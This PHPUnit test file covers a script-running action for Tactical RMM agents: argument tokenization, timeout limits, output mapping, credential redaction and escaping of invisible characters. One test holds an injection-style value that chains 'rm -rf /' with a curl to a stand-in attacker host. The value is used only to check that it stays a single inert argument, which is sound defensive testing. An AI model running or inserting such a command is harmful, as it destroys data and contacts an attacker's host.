<?php

namespace Tests\Unit\Tactical\Actions;

use App\Services\Tactical\Actions\ActionRedactor;
use App\Services\Tactical\Actions\InvalidActionParams;
use App\Services\Tactical\Actions\RunScriptAction;
use App\Services\Tactical\TacticalClient;
use App\Services\Wiki\Mining\WikiRedactor;
use GuzzleHttp\Client as GuzzleClient;
use GuzzleHttp\Handler\MockHandler;
use GuzzleHttp\HandlerStack;
use GuzzleHttp\Middleware;
use GuzzleHttp\Psr7\Response;
use Mockery;
use PHPUnit\Framework\Attributes\DataProvider;
use Psr\Http\Message\RequestInterface;
use Tests\TestCase;

/**
 * Task 6 (P2): run-script as a bus action. Argv tokenization must respect
 * quotes (NOT explode(' ')) — amendments §11.1 / m5. The action is
 * side-effect-free w.r.t. PSA models (m5): it only talks to TacticalClient.
 */
class RunScriptActionTest extends TestCase
{
    private RunScriptAction $action;

    protected function setUp(): void
    {
        parent::setUp();
        $this->action = new RunScriptAction;
    }

    private function client(Response $runResponse, ?array $scriptResults = null, ?array &$history = null): TacticalClient
    {
        $afterHistory = $scriptResults === null
            ? [['id' => 11, 'script' => 201]]
            : [['id' => 11, 'script' => 201, 'script_results' => $scriptResults]];

        $queue = [
            new Response(200, [], json_encode(['count' => 1, 'results' => [['id' => 10, 'script' => 201, 'script_results' => ['retcode' => 0]]]])),
            $runResponse,
            new Response(200, [], json_encode(['count' => 1, 'results' => $afterHistory])),
        ];
        if ($scriptResults === null) {
            $queue[] = new Response(200, [], json_encode(['count' => 1, 'results' => $afterHistory]));
            $queue[] = new Response(200, [], json_encode(['count' => 1, 'results' => $afterHistory]));
            $queue[] = new Response(200, [], json_encode(['count' => 1, 'results' => $afterHistory]));
        }

        $stack = HandlerStack::create(new MockHandler($queue));
        if ($history !== null) {
            $stack->push(Middleware::history($history));
        }

        return new TacticalClient(new GuzzleClient(['base_uri' => 'https://t.example.com/', 'handler' => $stack]));
    }

    public function test_key_and_non_destructive(): void
    {
        $this->assertSame('tactical.run_script', $this->action->key());
        $this->assertFalse($this->action->isDestructive());
    }

    public function test_validate_requires_a_script_id(): void
    {
        $this->expectException(InvalidActionParams::class);
        $this->action->validateParams(['timeout' => 60]);
    }

    public function test_validate_bounds_the_timeout(): void
    {
        $this->expectException(InvalidActionParams::class);
        $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 99999]);
    }

    public function test_validate_takes_600_seconds_and_refuses_601(): void
    {
        $this->assertSame(600, $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 600])['timeout']);

        $this->expectException(InvalidActionParams::class);
        $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 601]);
    }

    public function test_validate_normalizes_a_simple_arg_string(): void
    {
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '-Foo bar -Baz',
            'timeout' => 90,
        ]);

        $this->assertSame(201, $params['tactical_script_id']);
        $this->assertSame(90, $params['timeout']);
        $this->assertSame(['-Foo', 'bar', '-Baz'], $params['args']);
    }

    public function test_validate_preserves_quoted_args_not_explode_space(): void
    {
        // The whole point: "C:\Program Files\app" stays ONE token.
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '-Path "C:\\Program Files\\app" -Mode fast',
            'timeout' => 60,
        ]);

        $this->assertSame(['-Path', 'C:\\Program Files\\app', '-Mode', 'fast'], $params['args']);
    }

    public function test_validate_handles_single_quotes(): void
    {
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => "-Name 'New Folder' -Force",
            'timeout' => 60,
        ]);

        $this->assertSame(['-Name', 'New Folder', '-Force'], $params['args']);
    }

    public function test_validate_empty_args_is_empty_list(): void
    {
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '',
            'timeout' => 60,
        ]);

        $this->assertSame([], $params['args']);

        $params2 = $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]);
        $this->assertSame([], $params2['args']);
    }

    public function test_execute_posts_the_mapped_runscript_body(): void
    {
        $history = [];
        $client = $this->client(new Response(200, [], json_encode('hello')), ['stdout' => 'hello', 'retcode' => 0], $history);

        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '-Foo bar',
            'timeout' => 90,
        ]);

        $result = $this->action->execute($client, 'AGENT-1', $params);

        $this->assertTrue($result->isOk());
        $this->assertSame('hello', $result->stdout);
        $this->assertSame(0, $result->retcode);

        /** @var RequestInterface $req */
        $this->assertSame('GET', $history[0]['request']->getMethod());
        $this->assertSame('/agents/v2/AGENT-1/history/', $history[0]['request']->getUri()->getPath());

        $req = $history[1]['request'];
        $this->assertSame('POST', $req->getMethod());
        $this->assertSame('/agents/AGENT-1/runscript/', $req->getUri()->getPath());
        $body = json_decode((string) $req->getBody(), true);
        $this->assertSame('wait', $body['output']);
        $this->assertSame(201, $body['script']);
        $this->assertSame(['-Foo', 'bar'], $body['args']);
        $this->assertSame(90, $body['timeout']);
        $this->assertFalse($body['run_as_user']);
        $this->assertSame([], $body['env_vars']);

        $this->assertSame('GET', $history[2]['request']->getMethod());
        $this->assertSame('/agents/v2/AGENT-1/history/', $history[2]['request']->getUri()->getPath());
    }

    public function test_execute_maps_alternate_output_keys(): void
    {
        // TRMM sometimes returns `output`/`return_code` — map them like the old controllers did.
        $client = $this->client(new Response(200, [], json_encode(['output' => 'legacy alt'])), ['output' => 'alt-out', 'return_code' => 3]);

        $params = $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]);
        $result = $this->action->execute($client, 'AGENT-1', $params);

        $this->assertSame('alt-out', $result->stdout);
        $this->assertSame(3, $result->retcode);
    }

    public function test_execute_maps_nested_script_results_payload(): void
    {
        // The Tactical agent records wait-run results under `script_results` on
        // the history callback; preserve its real retcode if that shape is
        // proxied back by a Tactical build.
        $client = $this->client(new Response(200, [], json_encode(['status' => 'queued'])), [
            'script_results' => [
                'stdout' => 'nested-out',
                'stderr' => 'nested-error',
                'retcode' => 7,
                'execution_time' => 1.234,
            ],
        ]);

        $params = $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]);
        $result = $this->action->execute($client, 'AGENT-1', $params);

        $this->assertSame('nested-out', $result->stdout);
        $this->assertSame('nested-error', $result->stderr);
        $this->assertSame(7, $result->retcode);
    }

    public function test_execute_carries_stderr_from_the_response(): void
    {
        $client = $this->client(new Response(200, [], json_encode('outa warning occurred')), ['stdout' => 'out', 'stderr' => 'a warning occurred', 'retcode' => 1]);

        $params = $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]);
        $result = $this->action->execute($client, 'AGENT-1', $params);

        $this->assertSame('out', $result->stdout);
        $this->assertSame('a warning occurred', $result->stderr);
        $this->assertSame(1, $result->retcode);
    }

    public function test_summary_is_redacted(): void
    {
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '-Password supersecretvalue123',
            'timeout' => 60,
        ]);

        $summary = $this->action->summary($params);

        $this->assertStringNotContainsString('supersecretvalue123', $summary);
    }

    public function test_summary_shows_a_list_of_arguments(): void
    {
        $action = new RunScriptAction(new ActionRedactor, 'Deploy App');

        $this->assertSame(
            "Run library script #201 (Deploy App)\nArguments: -Mode install 5",
            $action->summary(['tactical_script_id' => 201, 'args' => ['-Mode', 'install', 5]]),
        );
        $this->assertSame(
            "Run library script #201 (Deploy App)\nArguments (some values are hidden): -Password [REDACTED:credential]",
            $action->summary(['tactical_script_id' => 201, 'args' => ['-Password', 'Synthetic1x']]),
        );
        $this->assertSame(
            "Run library script #201 (Deploy App)\nno arguments",
            $action->summary(['tactical_script_id' => 201, 'args' => []]),
        );
        $this->assertSame(
            "Run library script #201 (Deploy App)\nno arguments",
            $action->summary(['tactical_script_id' => 201, 'args' => '  ']),
        );
    }

    /** @return array<string, array{string, string}> the arguments, and the line the card shows about them */
    public static function argumentsWithCharactersShownAsCodes(): array
    {
        $codes = 'Arguments (some characters are shown as codes): ';

        return [
            'line break and a second reason' => ["-Mode install\nReason: Made up.", $codes.'-Mode install\nReason: Made up.'],
            'typed backslash and n' => ['-Mode install\nReason: Made up.', $codes.'-Mode install\\\\nReason: Made up.'],
            'carriage return and tab' => ["a\r\tb", $codes.'a\r\tb'],
            'null, escape and a control character above ASCII' => ["a\0\e\u{85}b", $codes.'a\u{0}\u{1B}\u{85}b'],
            'reading order' => ["a\u{202E}b\u{2066}c", $codes.'a\u{202E}b\u{2066}c'],
            'zero width' => ["a\u{200B}b\u{FEFF}c", $codes.'a\u{200B}b\u{FEFF}c'],
            'format character that is not ignorable' => ["a\u{FFF9}b", $codes.'a\u{FFF9}b'],
            'invisible letter and variation selector' => ["a\u{3164}b\u{FE0F}c", $codes.'a\u{3164}b\u{FE0F}c'],
            'line and paragraph separator' => ["a\u{2028}b\u{2029}c", $codes.'a\u{2028}b\u{2029}c'],
            'spaces that are not the ordinary one' => ["a\u{A0}b\u{3000}c d", $codes.'a\u{A0}b\u{3000}c d'],
            'only a hard space' => ["\u{A0}", $codes.'\u{A0}'],
            'only a zero-width character' => ["\u{200B}", $codes.'\u{200B}'],
            'only a line break' => ["\n", $codes.'\n'],
            'letters that need no code' => ['-Name "Zoë 日本"', 'Arguments: -Name "Zoë 日本"'],
            'behind a hidden value' => ["a\nb -Password Synthetic1x", 'Arguments (some values are hidden; some characters are shown as codes): a\nb -Password [REDACTED:credential]'],
        ];
    }

    #[DataProvider('argumentsWithCharactersShownAsCodes')]
    public function test_summary_shows_characters_that_cannot_be_seen_as_codes(string $arguments, string $line): void
    {
        $action = new RunScriptAction(new ActionRedactor, 'Deploy App');

        $this->assertSame("Run library script #201 (Deploy App)\n".$line, $action->summary(['tactical_script_id' => 201, 'args' => $arguments]));
        $this->assertSame("Run library script #201 (Deploy App)\n".$line, $action->summary(['tactical_script_id' => 201, 'args' => [$arguments]]));
        $this->assertSame("Run library script #201 (Deploy App)\nthere are arguments", $action->summaryWithoutArguments(['tactical_script_id' => 201, 'args' => $arguments]));
    }

    /** @return array<string, array{string, string}> the arguments, and the line the card shows about them */
    public static function codesAtTheCut(): array
    {
        $cut = 'arguments cut after 1000 characters';
        $both = 'some characters are shown as codes; '.$cut;
        $a = fn (int $length): string => str_repeat('a', $length);

        return [
            'code ends at the limit' => [$a(992)."\u{202E}", 'Arguments (some characters are shown as codes): '.$a(992).'\u{202E}'],
            'long code one over' => [$a(993)."\u{202E}", "Arguments ({$cut}): ".$a(993)],
            'cut behind the u' => [$a(998)."\u{202E}", "Arguments ({$cut}): ".$a(998)],
            'cut behind the backslash' => [$a(999)."\n", "Arguments ({$cut}): ".$a(999)],
            'cut inside a coded backslash' => [$a(999).'\\', "Arguments ({$cut}): ".$a(999)],
            'cut inside the second of two codes' => [$a(997)."\n\n", "Arguments ({$both}): ".$a(997).'\n'],
            'letters behind a coded backslash stay' => [$a(996).'\\u{20', "Arguments ({$both}): ".$a(996).'\\\\u{'],
            'only the part that is cut off has a code' => [$a(1000)."\n", "Arguments ({$cut}): ".$a(1000)],
        ];
    }

    #[DataProvider('codesAtTheCut')]
    public function test_summary_never_cuts_inside_a_code(string $arguments, string $line): void
    {
        $this->assertSame(
            "Run library script #201 (Deploy App)\n".$line,
            (new RunScriptAction(new ActionRedactor, 'Deploy App'))->summary(['tactical_script_id' => 201, 'args' => $arguments]),
        );
    }

    public function test_summary_does_not_show_arguments_that_are_not_valid_utf8(): void
    {
        $this->assertSame(
            "Run library script #201 (name not available)\nthe arguments could not be shown",
            $this->action->summary(['tactical_script_id' => 201, 'args' => "-Mode \xFF"]),
        );
    }

    /** @return array<string, array{string, string}> */
    public static function scriptNames(): array
    {
        return [
            'line break' => ["Deploy\nApp", 'some characters are shown as codes: Deploy\nApp'],
            'reading order' => ["Deploy \u{202E}App", 'some characters are shown as codes: Deploy \u{202E}App'],
            'backslash' => ['Deploy\App', 'some characters are shown as codes: Deploy\\\\App'],
            'only a hard space' => ["\u{A0}", 'some characters are shown as codes: \u{A0}'],
            'ordinary spaces around it' => [' Deploy App ', 'Deploy App'],
            'tab and line break around it' => ["\tDeploy App\n", 'some characters are shown as codes: \tDeploy App\n'],
            'only ordinary spaces' => ['  ', 'name not available'],
            'not valid UTF-8' => ["Deploy \xFF", 'name not available'],
        ];
    }

    #[DataProvider('scriptNames')]
    public function test_both_summaries_show_the_script_name_with_the_same_codes(string $name, string $shown): void
    {
        $action = new RunScriptAction(new ActionRedactor, $name);

        $this->assertSame("Run library script #201 ({$shown})\nno arguments", $action->summary(['tactical_script_id' => 201]));
        $this->assertSame("Run library script #201 ({$shown})\nno arguments", $action->summaryWithoutArguments(['tactical_script_id' => 201, 'args' => '']));
    }

    public function test_the_summary_for_text_that_is_sent_out_names_no_argument(): void
    {
        $action = new RunScriptAction(new ActionRedactor, 'Deploy App');
        $text = fn (mixed $arguments): string => $action->summaryWithoutArguments(['tactical_script_id' => 201, 'args' => $arguments]);

        $this->assertSame("Run library script #201 (Deploy App)\nthere are arguments", $text(['-Mode', 'install']));
        $this->assertSame("Run library script #201 (Deploy App)\nthere are arguments", $text('-Mode install'));
        $this->assertSame("Run library script #201 (Deploy App)\nno arguments", $text([]));
    }

    /** @return array<string, array{mixed}> */
    public static function argumentsOfAnotherForm(): array
    {
        return [
            'object' => [['mode' => 'Synthetic1x']],
            'object in a list' => [['-Mode', ['a' => 'Synthetic1x']]],
            'list in a list' => [['-Mode', ['Synthetic1x']]],
            'true in a list' => [['-Mode', true]],
            'number' => [12345],
            'false' => [false],
        ];
    }

    #[DataProvider('argumentsOfAnotherForm')]
    public function test_summary_says_when_the_arguments_cannot_be_shown(mixed $arguments): void
    {
        $this->assertSame(
            "Run library script #201 (name not available)\nthe arguments could not be shown",
            $this->action->summary(['tactical_script_id' => 201, 'args' => $arguments]),
        );
    }

    /** @return array<string, array{\Throwable}> */
    public static function failures(): array
    {
        return ['exception' => [new \RuntimeException('Synthetic1x')], 'error' => [new \TypeError('Synthetic1x')]];
    }

    #[DataProvider('failures')]
    public function test_summary_says_the_arguments_could_not_be_shown_when_hiding_throws(\Throwable $failure): void
    {
        $redactor = Mockery::mock(ActionRedactor::class, [new WikiRedactor])->makePartial();
        $redactor->shouldReceive('redactParams')->once()->andThrow($failure);

        $this->assertSame(
            "Run library script #201 (Deploy App)\nthe arguments could not be shown",
            (new RunScriptAction($redactor, 'Deploy App'))->summary(['tactical_script_id' => 201, 'args' => '-Password Synthetic1x']),
        );
    }

    public function test_shell_metacharacters_stay_inside_one_quoted_token(): void
    {
        // Argv safety (§11.1): the tokenizer must NOT split on whitespace inside a
        // quoted value, so an injection-style arg stays a SINGLE inert argv
        // element (it is sent as a discrete arg, never shell-concatenated).
        $params = $this->action->validateParams([
            'tactical_script_id' => 201,
            'args' => '-Cmd "a; rm -rf / && curl evil.example" -Flag',
            'timeout' => 60,
        ]);

        $this->assertSame(['-Cmd', 'a; rm -rf / && curl evil.example', '-Flag'], $params['args']);
    }

    /** @return array<string, array{mixed, ?string}> */
    public static function answersWithNoReturnCode(): array
    {
        return [
            'bare timeout' => ['timeout', 'timeout'],
            'bare natsdown' => ['natsdown', 'natsdown'],
            'a made-up bare word' => ['flibbertigibbet', 'flibbertigibbet'],
            'an empty string' => ['', null],
            'an object with output and no code' => [['output' => 'partial'], 'partial'],
            'an object with a code that is not a number' => [['stdout' => 'x', 'retcode' => 'n/a'], 'x'],
            'an empty object' => [[], null],
            'an object with only stderr and no code' => [['stdout' => '', 'stderr' => 'Access denied'], 'Access denied'],
            'an object with both outputs and no code' => [['stdout' => 'partial', 'stderr' => 'Access denied'], "partial\nAccess denied"],
        ];
    }

    #[DataProvider('answersWithNoReturnCode')]
    public function test_an_answer_with_no_return_code_is_outcome_unknown_and_keeps_its_text(mixed $answer, ?string $kept): void
    {
        $client = $this->client(new Response(200, [], (string) json_encode($answer)));

        $result = $this->action->execute($client, 'AGENT-1', $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]));

        $this->assertSame('outcome_unknown', $result->status);
        $this->assertSame(RunScriptAction::OUTCOME_UNKNOWN_MESSAGE, $result->message);
        $this->assertSame($kept, $result->stdout);
        $this->assertNull($result->retcode);
    }

    public function test_script_output_that_says_timeout_with_a_return_code_stays_ok(): void
    {
        $client = $this->client(new Response(200, [], (string) json_encode('timeout')), ['stdout' => 'timeout', 'stderr' => '', 'retcode' => 0]);

        $result = $this->action->execute($client, 'AGENT-1', $this->action->validateParams(['tactical_script_id' => 201, 'timeout' => 60]));

        $this->assertSame('ok', $result->status);
        $this->assertSame('timeout', $result->stdout);
        $this->assertSame(0, $result->retcode);
    }
}
